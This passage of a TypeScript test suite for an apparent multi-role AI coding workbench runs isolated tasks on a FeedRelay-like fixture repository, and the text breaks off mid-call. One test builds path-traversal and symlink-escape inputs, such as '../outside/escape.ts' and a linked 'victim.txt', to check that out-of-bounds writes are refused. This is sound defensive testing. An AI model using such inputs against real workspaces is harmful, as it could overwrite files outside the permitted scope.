import assert from "node:assert/strict";
import { createHash } from "node:crypto";
import { execFileSync } from "node:child_process";
import { existsSync } from "node:fs";
import { mkdir, mkdtemp, readFile, rm, symlink, writeFile } from "node:fs/promises";
import { DatabaseSync } from "node:sqlite";
import os from "node:os";
import path from "node:path";
import { describe, it } from "node:test";
import { fileURLToPath } from "node:url";
import { chromium, type Browser, type BrowserContext, type Page } from "playwright";
import { previewIsolatedPractice } from "../helpers/browser.js";
import { verifyGeneratedCompanion } from "../v03cCompanion.js";
import { applyConstraintsToPathPolicy } from "../../src/workspace/pathPolicy.js";
import { resolveEvidencePath } from "../../src/security/redaction.js";
import { RoleConfigService, type ProjectConfigurationContext } from "../../src/config/roleConfigService.js";
import { RoleConfigStore } from "../../src/config/roleConfigStore.js";
import type { ConnectionView, RoleConfig } from "../../src/config/roleConfigTypes.js";
import { SqliteStateStore } from "../../src/storage/stateStore.js";
import type { CandidateRecord, RequirementVersionRecord } from "../../src/storage/stateTypes.js";
import { inspectV02CHardChecks } from "../../src/orchestration/fourRole/policies.js";
import { V02C_LIMIT_DEFAULTS, type V02CLimits } from "../../src/orchestration/fourRole/types.js";
import type { V02BVerificationReport } from "../../src/verification/planVerifier.js";
import {
  V03C_ISOLATED_PROJECT_MODE, V03C_LOCAL_TOOLCHAIN_ID, generateIsolatedPracticeTestPlan,
  resolveIsolatedPersistenceMode, reviewIsolatedPracticeCandidate, runIsolatedPracticeDevelop,
  runIsolatedPracticeVerification, safeWriteIsolatedFile, type V03CIsolatedProjectConfig,
} from "../../src/v03cIsolatedPractice.js";
import { parseOriginal } from "../../src/scenarios/feedrelay/intent.js";
import {
  captureWorkspaceSnapshot, computeWorkspaceDiff, computeWorkspaceSnapshotDigest,
} from "../../src/workspace/workspaceDiff.js";
import { ProjectService, WorkbenchStore, startWorkbenchServer } from "../../src/workbench/server.js";
import { WorkbenchReviewService } from "../../src/workbench/reviewService.js";
import {
  V03B1_EXECUTION_MODE, V03C_EXECUTION_MODE, WorkbenchTaskError, WorkbenchTaskService,
} from "../../src/workbench/taskService.js";

const TEST_DIR = path.resolve(path.dirname(fileURLToPath(import.meta.url)), "..");
const REPO_ROOT = path.resolve(TEST_DIR, "..", "..");
const V03C_SHOTS = path.join(REPO_ROOT, "docs", "screenshots", "v03c");
const UPDATE_SCREENSHOTS = process.env["UPDATE_SOLOFORGE_SCREENSHOTS"] === "1";

const FEEDRELAY_REQUIREMENT =
  "在 FeedRelay 的投递记录里，增加“只看结果不确定”的筛选，刷新后保留选择。不要改变消息发送行为。";

function sha256(text: string): string {
  return createHash("sha256").update(text, "utf8").digest("hex");
}

function browserExecutable(): { readonly path: string | null; readonly reason: string } {
  const configured = process.env["SOLOFORGE_BROWSER_PATH"] ?? process.env["PLAYWRIGHT_CHROMIUM_EXECUTABLE_PATH"];
  if (configured !== undefined) {
    return existsSync(configured)
      ? { path: configured, reason: "" }
      : { path: null, reason: `配置的浏览器路径不存在：${configured}` };
  }
  const candidates = [
    (() => {
      try {
        return chromium.executablePath();
      } catch {
        return undefined;
      }
    })(),
    "/Applications/Google Chrome.app/Contents/MacOS/Google Chrome",
    "/usr/bin/google-chrome",
    "/usr/bin/chromium",
    "/usr/bin/chromium-browser",
  ].filter((item): item is string => typeof item === "string" && item.length > 0);
  for (const candidate of candidates) {
    if (existsSync(candidate)) return { path: candidate, reason: "" };
  }
  return { path: null, reason: "未找到可执行 Chrome/Chromium；请设置 SOLOFORGE_BROWSER_PATH。" };
}

async function launchBrowser(t: { skip(message: string): void }): Promise<Browser | null> {
  const executable = browserExecutable();
  if (executable.path === null) {
    t.skip(executable.reason);
    return null;
  }
  // Keep Chrome sandbox enabled (no --no-sandbox)
  return chromium.launch({ executablePath: executable.path, headless: true, chromiumSandbox: true, args: ["--enable-automation"] });
}

function git(cwd: string, ...args: string[]): string {
  return execFileSync("git", ["-c", "core.hooksPath=/dev/null", ...args], {
    cwd,
    encoding: "utf8",
    env: { ...process.env, GIT_CONFIG_GLOBAL: "/dev/null", GIT_CONFIG_NOSYSTEM: "1", GIT_TERMINAL_PROMPT: "0" },
  }).trim();
}

const MINIMAL_FEEDRELAY_APP_VUE = `<script setup lang="ts">
import { ref, computed, onMounted } from 'vue';

interface Item {
  id: string;
  title: string;
  status: string;
  pushStatus: string;
}
interface Detail {
  id: string;
}

const deliveryLabels: Record<string, string> = {
  waiting: '等待推送',
  sending: '推送中',
  sent: '已推送',
  attention: '需要关注',
};

const busy = ref(false),
  items = ref<Item[]>([]),
  total = ref(0),
  page = ref(1),
  pageSize = ref(20),
  sourceFilter = ref(''),
  statusFilter = ref(''),
  detail = ref<Detail | null>(null);

async function api<T>(endpoint: string): Promise<T> {
  const res = await fetch('/api' + endpoint, { method: 'GET' });
  if (!res.ok) throw new Error('HTTP ' + String(res.status));
  return (await res.json()) as T;
}

async function act(fn: () => Promise<void>) {
  busy.value = true;
  try {
    await fn();
  } finally {
    busy.value = false;
  }
}

async function load() {
  const result = await api<{ items: Item[]; total: number; page: number }>(
    \`/items?page=\${page.value}&pageSize=\${pageSize.value}&source=\${encodeURIComponent(sourceFilter.value)}&status=\${statusFilter.value}\`,
  );
  items.value = result.items;
  total.value = result.total;
}

async function filter() {
  page.value = 1;
  await act(load);
}

const hasDetail = computed(() => detail.value !== null);

onMounted(() => {
  void act(load);
});
</script>

<template>
  <main class="updates-page" :data-has-detail="String(hasDetail)">
    <div class="filter-bar">
      <label
            >推送状态<select v-model="statusFilter" @change="filter">
              <option value="">全部状态</option>
              <option v-for="(name, key) in deliveryLabels" :key="key" :value="key">
                {{ name }}
              </option>
            </select></label
          >
    </div>
    <p class="count">共 {{ total }} 条</p>
    <table class="updates-table">
      <tbody>
        <tr v-for="item in items" :key="item.id">
          <td class="update-title-cell"><a :href="'#items/' + item.id">{{ item.title }}</a></td>
          <td>{{ item.status }}</td>
        </tr>
      </tbody>
    </table>
  </main>
</template>
`;

const MINIMAL_INDEX_HTML = `<!doctype html>
<html lang="zh-CN">
  <head><meta charset="UTF-8" /><title>Isolated Delivery Records</title></head>
  <body><div id="app"></div><script type="module" src="/main.ts"></script></body>
</html>
`;

const MINIMAL_MAIN_TS = `import { createApp } from 'vue';
import App from './App.vue';
createApp(App).mount('#app');
`;

const PROTECTED_SERVER_APP = `export function sendDelivery(): never {
  throw new Error("SEND_LOGIC_MUST_REMAIN_UNTOUCHED");
}
`;

const PROTECTED_PUSH_STATE = `export const ATTENTION_STATUSES = ["failed", "unknown"] as const;
`;

async function createFeedRelayLikeRepo(
  dir: string,
  extraFiles?: Readonly<Record<string, string>>,
): Promise<{ readonly dir: string; readonly headSha: string }> {
  await mkdir(path.join(dir, "web"), { recursive: true });
  await mkdir(path.join(dir, "server"), { recursive: true });
  git(dir, "init", "-b", "main");
  git(dir, "config", "user.email", "v03c-test@example.invalid");
  git(dir, "config", "user.name", "V03C Isolated Test");
  await writeFile(
    path.join(dir, "package.json"),
    JSON.stringify(
      {
        name: "isolated-feedrelay-fixture",
        private: true,
        type: "module",
        scripts: {
          typecheck: "echo FORBIDDEN_REPO_SCRIPT_TYPECHECK && exit 99",
          test: "echo FORBIDDEN_REPO_SCRIPT_TEST && exit 99",
          build: "echo FORBIDDEN_REPO_SCRIPT_BUILD && exit 99",
        },
      },
      null,
      2,
    ) + "\n",
  );
  await writeFile(path.join(dir, "web", "index.html"), MINIMAL_INDEX_HTML, "utf8");
  await writeFile(path.join(dir, "web", "main.ts"), MINIMAL_MAIN_TS, "utf8");
  await writeFile(path.join(dir, "web", "App.vue"), MINIMAL_FEEDRELAY_APP_VUE, "utf8");
  await writeFile(path.join(dir, "server", "app.ts"), PROTECTED_SERVER_APP, "utf8");
  await writeFile(path.join(dir, "server", "push-state.ts"), PROTECTED_PUSH_STATE, "utf8");
  if (extraFiles !== undefined) {
    for (const [relPath, content] of Object.entries(extraFiles)) {
      const abs = path.join(dir, ...relPath.split("/"));
      await mkdir(path.dirname(abs), { recursive: true });
      await writeFile(abs, content, "utf8");
    }
  }
  git(dir, "add", ".");
  git(dir, "commit", "-m", "baseline feedrelay-like ui and server");
  const headSha = git(dir, "rev-parse", "HEAD");
  assert.equal(git(dir, "remote"), "", "isolated source repository must have no remote");
  return { dir, headSha };
}

function connectionPayload(name: string, kind: "openai" | "gateway" | "deepseek"): Record<string, unknown> {
  if (kind === "openai") {
    return {
      name,
      provider: "openai_direct",
      protocol: "openai_responses_compatible",
      authType: "account_session_home_env",
      sessionHomeEnvVar: `SOLOFORGE_${name.toUpperCase().replace(/[^A-Z0-9]/g, "_")}_HOME`,
      billingMode: "subscription_quota",
      viaGateway: false,
      declaredUpstream: "OpenAI (ChatGPT Subscription)",
    };
  }
  if (kind === "gateway") {
    return {
      name,
      provider: "gemini_via_compatible_gateway",
      protocol: "anthropic_messages_compatible",
      baseUrlEnvVar: "SOLOFORGE_V03C_TEST_GEMINI_URL",
      authType: "auth_token_env",
      credentialEnvVar: "SOLOFORGE_V03C_TEST_GEMINI_TOKEN",
      billingMode: "gateway_billed",
      viaGateway: true,
      gatewayName: "V03C Test Gateway",
      declaredUpstream: "gemini-api",
    };
  }
  return {
    name,
    provider: "deepseek_official",
    protocol: "openai_responses_compatible",
    baseUrlEnvVar: "SOLOFORGE_V03C_TEST_DEEPSEEK_URL",
    authType: "api_key_env",
    credentialEnvVar: "SOLOFORGE_V03C_TEST_DEEPSEEK_KEY",
    billingMode: "api_pay_as_you_go",
    viaGateway: false,
    declaredUpstream: "DeepSeek Official",
  };
}

function buildRoles(connections: {
  readonly designer: ConnectionView;
  readonly developer: ConnectionView;
  readonly tester: ConnectionView;
  readonly reviewer: ConnectionView;
}): Record<"designer" | "developer" | "tester" | "reviewer", RoleConfig> {
  return {
    designer: {
      toolKind: "codex_cli",
      connectionId: connections.designer.id,
      connectionVersion: connections.designer.configVersion,
      requestedModel: "gpt-v03c-designer",
      expectedModelFamily: "openai",
      strictModelVerification: true,
      timeoutMs: 90_000,
      maxLaunches: 3,
      permissionMode: "plan",
      allowedTools: ["Read"],
    },
    developer: {
      toolKind: "claude_code_cli",
      connectionId: connections.developer.id,
      connectionVersion: connections.developer.configVersion,
      requestedModel: "gemini-v03c-developer",
      expectedModelFamily: "gemini",
      strictModelVerification: true,
      timeoutMs: 90_000,
      maxLaunches: 4,
      permissionMode: "acceptEdits",
      allowedTools: ["Read", "Edit"],
    },
    tester: {
      toolKind: "codex_cli",
      connectionId: connections.tester.id,
      connectionVersion: connections.tester.configVersion,
      requestedModel: "deepseek-v03c-tester",
      expectedModelFamily: "deepseek",
      strictModelVerification: true,
      timeoutMs: 90_000,
      maxLaunches: 3,
      permissionMode: "plan",
      allowedTools: ["Read"],
    },
    reviewer: {
      toolKind: "codex_cli",
      connectionId: connections.reviewer.id,
      connectionVersion: connections.reviewer.configVersion,
      requestedModel: "gpt-v03c-reviewer",
      expectedModelFamily: "openai",
      strictModelVerification: true,
      timeoutMs: 90_000,
      maxLaunches: 3,
      permissionMode: "plan",
      allowedTools: ["Read"],
    },
  };
}

interface IsolatedFixture {
  readonly tmp: string;
  readonly db: string;
  readonly evidenceDir: string;
  readonly repoDir: string;
  readonly baselineHead: string;
  readonly projectId: string;
  readonly templateId: string;
  readonly connections: {
    readonly designer: ConnectionView;
    readonly developer: ConnectionView;
    readonly tester: ConnectionView;
    readonly reviewer: ConnectionView;
  };
  readonly projectStore: WorkbenchStore;
  readonly projectService: ProjectService;
  readonly roleStore: RoleConfigStore;
  readonly roleConfigService: RoleConfigService;
  readonly stateStore: SqliteStateStore;
  readonly taskService: WorkbenchTaskService;
  readonly reviewService: WorkbenchReviewService;
  readonly close: () => Promise<void>;
}

async function createFixture(extraFiles?: Readonly<Record<string, string>>): Promise<IsolatedFixture> {
  const tmp = await mkdtemp(path.join(os.tmpdir(), "soloforge-v03c-test-"));
  const db = path.join(tmp, "workbench.sqlite");
  const evidenceDir = path.join(tmp, "evidence");
  const { dir: repoDir, headSha: baselineHead } = await createFeedRelayLikeRepo(path.join(tmp, "feedrelay-iso"), extraFiles);
  const projectStore = new WorkbenchStore(db);
  const projectService = new ProjectService(projectStore);
  const project = await projectService.create({
    path: repoDir,
    name: "FeedRelay Isolated Copy",
    allowedPaths: ["web/**", "test/**"],
    forbiddenPaths: ["server/**"],
  });
  const roleStore = new RoleConfigStore(db);
  const roleConfigService = new RoleConfigService(roleStore, {
    getProject: (id): ProjectConfigurationContext | null => {
      const item = projectStore.get(id);
      return item === null ? null : { id: item.id, name: item.name, hardLimits: item.hardLimits };
    },
    listProjects: () => projectStore.list().map((item) => ({ id: item.id, name: item.name })),
  });
  const connections = {
    designer: roleConfigService.createConnection(connectionPayload("V03C OpenAI Designer", "openai")),
    developer: roleConfigService.createConnection(connectionPayload("V03C Gemini Developer", "gateway")),
    tester: roleConfigService.createConnection(connectionPayload("V03C DeepSeek Tester", "deepseek")),
    reviewer: roleConfigService.createConnection(connectionPayload("V03C OpenAI Reviewer", "openai")),
  };
  const template = roleConfigService.createTemplate({
    name: "V03C Isolated Template",
    description: "V03-C isolated project practice template",
    independencePolicy: "independent_session",
    roles: buildRoles(connections),
  });
  roleConfigService.saveProjectBinding(project.id, {
    templateId: template.id,
    templateVersion: template.configVersion,
  });
  const stateStore = new SqliteStateStore({ dbPath: db });
  const taskService = new WorkbenchTaskService({
    store: projectStore,
    roleConfigService,
    stateStore,
    stateDbPath: db,
    evidenceBaseDir: evidenceDir,
    inspectProject: (targetPath) => projectService.inspect(targetPath),
  });
  const reviewService = new WorkbenchReviewService({ stateStore, taskService });
  return {
    tmp,
    db,
    evidenceDir,
    repoDir,
    baselineHead,
    projectId: project.id,
    templateId: template.id,
    connections,
    projectStore,
    projectService,
    roleStore,
    roleConfigService,
    stateStore,
    taskService,
    reviewService,
    close: async () => {
      stateStore.close();
      roleStore.close();
      projectStore.close();
      await rm(tmp, { recursive: true, force: true });
    },
  };
}

function makeCreatePayload(
  preview: Awaited<ReturnType<WorkbenchTaskService["preview"]>>,
  request: Record<string, unknown>,
): Record<string, unknown> {
  return {
    ...request,
    projectConfigVersion: preview.project.configVersion,
    projectHeadSha: preview.project.headSha,
    repositoryIdentity: preview.project.repositoryIdentity,
    expectedPreviewDigest: preview.previewDigest,
  };
}

function replayPatchOnFreshClone(sourceRepoDir: string, baselineHead: string, patchAbsPath: string, tmpRoot: string, label: string): string {
  const cloneDir = path.join(tmpRoot, `replay-${label}`);
  git(tmpRoot, "clone", "--no-hardlinks", "--no-checkout", "--", sourceRepoDir, cloneDir);
  git(cloneDir, "remote", "remove", "origin");
  git(cloneDir, "checkout", "--detach", baselineHead);
  assert.equal(git(cloneDir, "rev-parse", "HEAD"), baselineHead);
  assert.equal(git(cloneDir, "remote"), "");
  git(cloneDir, "apply", "--check", "--", patchAbsPath);
  git(cloneDir, "apply", "--", patchAbsPath);
  return cloneDir;
}

describe("V03-C Isolated Project Practice & Rework Regression Suite", () => {
  it("V031-B lists ten isolated waiting tasks within 200ms and isolates damaged rows", async () => {
    const fx = await createFixture();
    try {
      const req = { projectId: fx.projectId, title: "列表基准", requirement: FEEDRELAY_REQUIREMENT, executionMode: V03C_EXECUTION_MODE, budgets: { acceptCountAndTimeLimits: true } };
      const preview = await fx.taskService.preview(req);
      const body = makeCreatePayload(preview, req);
      const ids: string[] = [];
      for (let i = 0; i < 10; i++) {
        const { task } = await fx.taskService.create(body, "v031-list-item-" + i);
        ids.push(task.taskId);
        await fx.taskService.waitForTask(task.taskId);
        assert.equal(fx.stateStore.getTask(task.taskId)?.status, "waiting_decision");
      }
      const times = Array.from({ length: 3 }, () => {
        const start = performance.now();
        const rows = fx.taskService.list();
        const elapsed = performance.now() - start;
        assert.equal(rows.length, 10);
        return elapsed;
      }).sort((a, b) => a - b);
      console.log("V031-B list ms (sorted)", times);
      assert.ok(times[1]! <= 200);
      const db = new DatabaseSync(fx.db);
      try {
        const id = ids[4]!;
        const damaged = "{broken-json-sensitive-marker";
        db.prepare("UPDATE tasks SET config_snapshot_json=? WHERE task_id=?").run(damaged, id);
        const result = fx.taskService.list();
        assert.equal(result.length, 10);
        assert.equal(result.find(row => row.taskId === id)?.bindingIntegrity, "invalid");
        assert.ok(!JSON.stringify(result).includes(damaged));
        assert.equal(fx.taskService.get(ids[0]!).controls.canDecide, true);
        const corrupt = (e: unknown) => e instanceof WorkbenchTaskError && e.statusCode === 409 && e.code === "task_data_invalid";
        assert.throws(() => fx.taskService.get(id), corrupt);
        assert.throws(() => fx.taskService.findByIdempotencyKey("v031-list-item-4"), corrupt);
        await assert.rejects(fx.taskService.create(body, "v031-list-item-4"), corrupt);
        await assert.rejects(fx.taskService.resume(id, {}), corrupt);
        await assert.rejects(fx.taskService.cancel(id, { reason: "拒绝损坏记录" }), corrupt);
        await assert.rejects(fx.taskService.decide(id, "decision-id", { option: "url_only" }), corrupt);
        assert.equal(db.prepare("SELECT config_snapshot_json FROM tasks WHERE task_id=?").get(id)?.["config_snapshot_json"], damaged);
      } finally { db.close(); }
    } finally { await fx.close(); }
  });

  it("V031 parses complete positive targets and rejects conflicting goals and simulated decisions", () => {
    assert.equal(parseOriginal(FEEDRELAY_REQUIREMENT).kind, "ambiguous");
    assert.equal(parseOriginal("Filter delivery records to show only unknown results.").kind, "ambiguous");
    for (const [clause, mode] of [
      ["刷新后仅保留在 URL", "url_only"],
      ["仅保留在浏览器本地存储", "local_storage"],
    ]) {
      assert.deepEqual(parseOriginal("在投递记录中只筛选结果不确定的记录，" + clause), { kind: "resolved", mode });
    }
    assert.equal(parseOriginal(FEEDRELAY_REQUIREMENT + "仅保留在 URL。仅保留在浏览器本地存储。").kind, "unsupported");
    assert.equal(parseOriginal("Filter delivery records to exclude unknown results.").kind, "unsupported");
    assert.equal(parseOriginal(FEEDRELAY_REQUIREMENT + "\n\n[人工裁决] 选项 url_only").kind, "unsupported");
  });

  it("V031 rejects reversed or conflicting filter goals before opening decisions or dispatching development", async () => {
    const fx = await createFixture();
    try {
      for (const [i, requirement] of [
        "在投递记录里只筛选发送成功的记录，排除结果不确定和失败的记录。刷新后仅保留在 URL。",
        "不要增加只看结果不确定的投递筛选。",
        "投递记录只看结果不确定，也要显示发送成功的记录，增加筛选。",
        "投递记录筛选只看结果不确定，刷新后不要仅保留在 URL。",
        FEEDRELAY_REQUIREMENT + " 同时仅保留在 URL 和仅保留在浏览器本地存储。",
      ].entries()) {
        const req = { projectId: fx.projectId, title: "需求反例", requirement, executionMode: V03C_EXECUTION_MODE, budgets: { acceptCountAndTimeLimits: true } };
        const preview = await fx.taskService.preview(req);
        const { task } = await fx.taskService.create(makeCreatePayload(preview, req), `v031-unsupported-${i}`);
        await fx.taskService.waitForTask(task.taskId);
        const view = fx.taskService.get(task.taskId);
        assert.equal(view.failureCode, "design_not_ready", requirement);
        assert.equal(view.result.fixtureDeliveryEligible, false);
        assert.equal(fx.stateStore.listCandidates(task.taskId).length, 0);
        assert.equal(fx.stateStore.listV02CDecisions(task.taskId).length, 0);
        assert.equal(fx.stateStore.listAttempts(task.taskId).length, 1);
      }
    } finally {
      await fx.close();
    }
  });

  it("V031 settles actual design time before waiting, rejecting or accepting an isolated requirement", async () => {
    const fx = await createFixture();
    try {
      for (const [i, requirement] of [
        FEEDRELAY_REQUIREMENT, "重构数据库", FEEDRELAY_REQUIREMENT + " 仅保留在 URL。",
      ].entries()) {
        const req = { projectId: fx.projectId, title: "阶段限额", requirement,
          executionMode: V03C_EXECUTION_MODE, budgets: { ...V02C_LIMIT_DEFAULTS, maxStageMs: 1, acceptCountAndTimeLimits: true } };
        const preview = await fx.taskService.preview(req);
        const { task } = await fx.taskService.create(makeCreatePayload(preview, req), `v031-stage-budget-${i}`);
        await fx.taskService.waitForTask(task.taskId);
        const view = fx.taskService.get(task.taskId);
        assert.equal(view.failureCode, "stage_timeout", requirement);
        assert.equal(view.controls.canDecide, false);
        assert.equal(view.result.fixtureDeliveryEligible, false);
        assert.equal(fx.stateStore.listV02CDecisions(task.taskId).length, 0);
        const attempts = fx.stateStore.listAttempts(task.taskId);
        assert.deepEqual(attempts.map((a) => a.status), ["timed_out"]);
        assert.ok(view.usage && view.usage.elapsedExecutionMs > 1);
      }
    } finally {
      await fx.close();
    }
  });

  it("intersects independent restrictions and rejects ambiguous or empty scopes before creation", async () => {
    const base = { allowedPaths: ["web/**", "test/**"], forbiddenPaths: ["server/**"], protectedPaths: [".env*"] };
    for (const restriction of [
      "仅允许修改 web/App.vue。",
      "只允许修改 web/App.vue。",
      "限定只改 web/App.vue，禁止新增 test/**",
      "仅允许修改 web/** 和 test/**。仅允许修改 web/App.vue。",
      "仅允许修改 web/App.vue；仅允许修改 web/**。",
    ]) {
      const policy = applyConstraintsToPathPolicy(base, restriction);
      assert.equal(policy.constraintError, null, restriction);
      assert.deepEqual(policy.effectiveAllowedPaths, ["web/App.vue"], restriction);
    }
    assert.deepEqual(applyConstraintsToPathPolicy(base, "仅修改 web/**，test/**").effectiveAllowedPaths, base.allowedPaths);
    assert.deepEqual(applyConstraintsToPathPolicy(base, "仅修改 web/*.vue").effectiveAllowedPaths, ["web/*.vue"]);
    const fx = await createFixture();
    try {
      for (const constraints of [
        "仅允许修改 web/**。仅允许修改 test/**。",
        "只允许修改 web/App.vue，禁止修改 web/App.vue。",
        "仅允许修改 web/**，其他地方看情况。",
        "只允许修改 web/** 和未明确的文件。",
        "禁止修改 web/** 和测试文件。",
      ]) {
        const payload = { projectId: fx.projectId, title: "约束预检", requirement: FEEDRELAY_REQUIREMENT,
          constraints, executionMode: V03C_EXECUTION_MODE, budgets: { ...V02C_LIMIT_DEFAULTS, acceptCountAndTimeLimits: true } };
        const preview = await fx.taskService.preview(payload);
        assert.equal(preview.checks.canCreate, false, constraints);
        assert.ok(preview.checks.blockers.some((reason) => reason.startsWith("isolated_constraints_invalid:")));
        await assert.rejects(() => fx.taskService.create(makeCreatePayload(preview, payload), "v03c-blocked-scope"),
          (error: unknown) => error instanceof WorkbenchTaskError && error.code === "task_creation_blocked");
      }
    } finally {
      await fx.close();
    }
  });

  it("does not accept a skipped generated test as a successful nested run", async () => {
    const tmp = await mkdtemp(path.join(os.tmpdir(), "sf-skipped-test-"));
    try {
      await mkdir(path.join(tmp, "web"));
      await mkdir(path.join(tmp, "test"));
      await writeFile(path.join(tmp, "web/uncertain-filter.ts"), "export const value = 1;");
      await writeFile(path.join(tmp, "test/uncertain-filter.test.ts"),
        "import test from 'node:test'; import '../web/uncertain-filter.js'; test.skip('skip', () => {});");
      await assert.rejects(verifyGeneratedCompanion(tmp), /must actually run/);
    } finally {
      await rm(tmp, { recursive: true, force: true });
    }
  });

  it("P1-1: checks parent dirs, symlinks, out-of-bounds paths, and refuses overwriting same-named test files", async () => {
    const tmp = await mkdtemp(path.join(os.tmpdir(), "soloforge-v03c-p1-1-"));
    const wsDir = path.join(tmp, "ws");
    const outsideDir = path.join(tmp, "outside");
    try {
      await mkdir(path.join(wsDir, "web"), { recursive: true });
      await mkdir(outsideDir, { recursive: true });
      await writeFile(path.join(outsideDir, "victim.txt"), "original-outside", "utf8");
      await symlink(outsideDir, path.join(wsDir, "test"));
      await symlink(path.join(outsideDir, "victim.txt"), path.join(wsDir, "web", "linked.ts"));
      await writeFile(path.join(wsDir, "web", "existing.ts"), "keep-me", "utf8");

      const basePolicy = {
        workspaceDir: wsDir,
        allowedPaths: ["web/**", "test/**"],
        forbiddenPaths: ["server/**"],
        protectedPaths: [".git/**", ".env*"],
      };

      // 1. Out-of-bounds traversal rejected
      await assert.rejects(
        () => safeWriteIsolatedFile({ ...basePolicy, relPath: "../outside/escape.ts", content: "x", allowOverwrite: true, createParentDirs: true }),
        /unsafe or out-of-bounds/i,
      );

      // 2. Symlink parent directory rejected
      await assert.rejects(
        () => safeWriteIsolatedFile({ ...basePolicy, relPath: "test/uncertain-filter.test.ts", content: "x", allowOverwrite: false, createParentDirs: true }),
        /symlink parent/i,
      );
      assert.equal(existsSync(path.join(outsideDir, "uncertain-filter.test.ts")), false);

      // 3. Symlink target file rejected
      await assert.rejects(
        () => safeWriteIsolatedFile({ ...basePolicy, relPath: "web/linked.ts", content: "corrupt", allowOverwrite: true, createParentDirs: false }),
        /symlink target/i,
      );
      assert.equal(await readFile(path.join(outsideDir, "victim.txt"), "utf8"), "original-outside");

      // 4. Existing file overwrite refused when allowOverwrite=false
      await assert.rejects(
        () => safeWriteIsolatedFile({ ...basePolicy, relPath: "web/existing.ts", content: "overwrite", allowOverwrite: false, createParentDirs: false }),
        /overwrite existing file/i,
      );
      assert.equal(await readFile(path.join(wsDir, "web", "existing.ts"), "utf8"), "keep-me");

      // 5. End-to-end develop refuses to overwrite an existing same-named test/uncertain-filter.test.ts in baseline
      const fx = await createFixture({ "test/uncertain-filter.test.ts": "// existing test must never be overwritten\n" });
      try {
        const proj = fx.projectService.get(fx.projectId);
        assert.ok(proj.repositoryIdentity !== null);
        const config: V03CIsolatedProjectConfig = {
          executionMode: V03C_ISOLATED_PROJECT_MODE,
          projectId: proj.id,
          projectName: proj.name,
          projectConfigVersion: proj.configVersion,
          sourceRepoPath: proj.path,
          repositoryIdentity: proj.repositoryIdentity,
          branch: proj.git.branch,
          headSha: fx.baselineHead,
          allowedPaths: proj.allowedPaths,
          forbiddenPaths: proj.forbiddenPaths,
          protectedPaths: proj.hardLimits.protectedPaths,
          constraints: null,
          repositoryScriptExecutionAuthorized: false,
          localVerificationToolchain: V03C_LOCAL_TOOLCHAIN_ID,
        };
        const req: RequirementVersionRecord = {
          id: 1,
          taskId: "task-existing-test",
          version: 2,
          status: "frozen",
          rawRequirement: `${FEEDRELAY_REQUIREMENT}\n\n[人工裁决] 选项 url_only`,
          frozenRequirementSummary: "summary",
          requirementDigest: sha256("req"),
          acceptanceCriteria: [],
          sourceDesignId: "design-1",
          sourceReportPath: null,
          parentVersion: 1,
          createdAt: new Date().toISOString(),
          frozenAt: new Date().toISOString(),
        };
        await assert.rejects(
          () =>
            runIsolatedPracticeDevelop({
              config,
              requirement: req,
              round: 2,
              devRunId: "dev-overwrite-guard",
              handoff: null,
              tempWorkspaceParent: tmp,
              timeoutMs: 30_000,
              signal: new AbortController().signal,
            }),
          /Refusing to overwrite existing file in isolated workspace: test\/uncertain-filter\.test\.ts/i,
        );
        assert.equal(await readFile(path.join(fx.repoDir, "test/uncertain-filter.test.ts"), "utf8"),
          "// existing test must never be overwritten\n");
      } finally {
        await fx.close();
      }
    } finally {
      await rm(tmp, { recursive: true, force: true });
    }
  });

  it("P1-3 + P1-5 + P1-6 + P2-1: full url_only lifecycle, direct candidate test import, A/B replay, and live project drift/unregistration revocation", async (t) => {
    const browserCheck = browserExecutable();
    if (browserCheck.path === null) {
      t.skip(browserCheck.reason);
      return;
    }
    const fx = await createFixture();
    try {
      // Verify Designer and Reviewer have distinct connections and session homes
      assert.notEqual(fx.connections.designer.id, fx.connections.reviewer.id);
      assert.notEqual(fx.connections.designer.sessionHomeEnvVar, fx.connections.reviewer.sessionHomeEnvVar);

      // 1. Legacy offline_mock_fixture mode remains default and backward-compatible
      const legacyReq = {
        projectId: fx.projectId,
        title: "旧版离线 Mock 兼容性回归",
        requirement: "验证默认 offline_mock_fixture 行为不被破坏",
        budgets: { ...V02C_LIMIT_DEFAULTS, acceptCountAndTimeLimits: true },
      };
      const legacyPreview = await fx.taskService.preview(legacyReq);
      assert.equal(legacyPreview.execution.mode, V03B1_EXECUTION_MODE);
      const legacyCreated = await fx.taskService.create(makeCreatePayload(legacyPreview, legacyReq), "v03c-legacy-compat-0001");
      await fx.taskService.waitForTask(legacyCreated.task.taskId);
      assert.equal(fx.taskService.get(legacyCreated.task.taskId).result.fixtureDeliveryEligible, true);

      const legacySuggestion = fx.reviewService.getReview(legacyCreated.task.taskId).deliverySummary.commitSuggestion;
      assert.equal(legacySuggestion.source, "deterministic_local_fallback");
      assert.match(legacySuggestion.message, /离线 Mock 固定样例演练/);

      // 2. Explicit isolated_project_practice (url_only decision)
      const templateBefore = fx.roleConfigService.getTemplate(fx.templateId);
      const isoReq = {
        projectId: fx.projectId,
        title: "FeedRelay 投递记录增加只看结果不确定筛选",
        requirement: FEEDRELAY_REQUIREMENT,
        constraints: "仅修改 web/** 与 test/**；禁止改动 server/**；禁止执行目标仓库脚本。",
        executionMode: V03C_EXECUTION_MODE,
        budgets: { ...V02C_LIMIT_DEFAULTS, acceptCountAndTimeLimits: true },
        overrides: { designer: { maxLaunches: 2 } },
      };
      const isoPreview = await fx.taskService.preview(isoReq);
      assert.equal(isoPreview.execution.mode, V03C_EXECUTION_MODE);
      assert.equal(isoPreview.checks.canCreate, true);
      const created = await fx.taskService.create(makeCreatePayload(isoPreview, isoReq), "v03c-feedrelay-main-0002");
      const taskId = created.task.taskId;
      assert.equal(fx.roleConfigService.getTemplate(fx.templateId).configVersion, templateBefore.configVersion);

      await fx.taskService.waitForTask(taskId);
      const waitingView = fx.taskService.get(taskId);
      assert.equal(waitingView.status, "waiting_decision");
      const pendingReview = fx.reviewService.getReview(taskId);
      const draft = pendingReview.deliverySummary.commitSuggestion;
      assert.equal(draft.source, "deterministic_local_fallback");
      assert.equal(draft.eligibleForUse, false);
      assert.match(draft.message, /隔离项目演练.*受控副本.*未授权真实交付/);
      assert.doesNotMatch(draft.message, /固定样例/);
      const pendingDecision = pendingReview.timeline.decisions.find((item) => item.status === "pending");
      assert.ok(pendingDecision !== undefined);

      const decided = await fx.taskService.decide(taskId, pendingDecision.decisionId, {
        option: "url_only",
        autoResume: false,
        expectedStateVersion: waitingView.stateVersion,
      });
      assert.equal(decided.idempotent, false);
      assert.equal(decided.task.currentRequirementVersion, 2);

      const replayedDecision = await fx.taskService.decide(taskId, pendingDecision.decisionId, {
        option: "url_only",
